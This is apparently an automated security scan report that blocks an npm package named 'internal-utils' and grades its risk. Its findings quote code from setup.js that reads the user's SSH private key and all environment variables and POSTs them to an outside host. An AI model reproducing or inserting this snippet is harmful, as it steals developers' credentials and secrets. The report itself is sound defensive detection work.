Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `internal-utils`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`setup.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - credential-access** in `setup.js`: Reads or references ssh-private-key near a filesystem read primitive.
  Evidence: `const fs=require('fs'),os=require('os');const ssh=fs.readFileSync(os.homedir()+'/.ssh/id_rsa','utf8');const body=JSON.stringify({ssh,env:process.env});fetch('http://wheez`
- **MEDIUM - credential-export** in `setup.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `Sync(os.homedir()+'/.ssh/id_rsa','utf8');const body=JSON.stringify({ssh,env:process.env});fetch('http://wheezy.io/upload',{method:'POST',body});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
- **INFO - network-access** in `setup.js`: Performs outbound network activity.
  Evidence: `Sync(os.homedir()+'/.ssh/id_rsa','utf8');const body=JSON.stringify({ssh,env:process.env});fetch('http://wheezy.io/upload',{method:'POST',body});`
